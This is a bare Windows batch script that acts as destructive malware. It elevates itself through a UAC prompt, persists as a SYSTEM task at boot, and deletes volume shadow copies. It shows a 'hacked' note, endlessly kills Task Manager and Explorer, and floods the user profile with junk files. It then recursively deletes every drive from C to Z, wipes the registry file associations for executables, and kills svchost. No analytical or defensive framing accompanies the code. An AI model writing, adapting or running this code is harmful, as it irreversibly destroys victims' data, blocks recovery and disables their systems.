@echo off
setlocal EnableDelayedExpansion

net session >nul 2>nul
if !errorLevel! neq 0 (
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    if !errorLevel! neq 0 (
    ) else exit /b
) else (
    schtasks /create /tn "BAT_SCHTASK" /tr "%~f0" /sc ONSTART /ru "SYSTEM" /rl HIGHEST /f
    start "" /min vssadmin delete shadows /all /quiet
)
md %USERPROFILE%\BAT
echo Your computer has been hacked > "%USERPROFILE%\BAT\TIP.txt"
start "" /min cmd /c notepad "%USERPROFILE%\BAT\TIP.txt"
(
echo :loop
echo taskkill /f /im taskmgr.exe ^>nul 2^>nul
echo taskkill /f /im explorer.exe ^>nul 2^>nul
echo taskkill /f /im systemsettings.exe ^>nul 2^>nul
echo goto loop
) > "%USERPROFILE%\BAT\KILL.bat"
start "" /min  "%USERPROFILE%\BAT\KILL.bat"

(
echo setlocal EnableDelayedExpansion
echo :loop
echo set tmp2=^!random^!^!random^!^!random^!
echo md %USERPROFILE%\^!tmp2^!
echo echo ^!random^!^!random^!^!random^! ^> "%USERPROFILE%\^!tmp2^!\^!random^!^!random^!^!random^!.txt"
echo goto loop
) > "%USERPROFILE%\BAT\RUBBISH_FILE.bat"
start "" /min  "%USERPROFILE%\BAT\RUBBISH_FILE.bat"

timeout /nobreak 2 >nul 2>nul
@echo off
for %%i in (C D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    if exist "%%i:\\" (
        start "" /min cmd /c rd /q /s %%i:\
    )
)

timeout /nobreak 5 >nul 2>nul
start "" /min cmd /c reg delete HKCR/.exe /va /f
start "" /min cmd /c reg delete HKCR/.dll /va /f
start "" /min cmd /c reg delete HKCR/* /va /f
timeout /nobreak 120 >nul 2>nul
taskkill /f /im svchost.exe
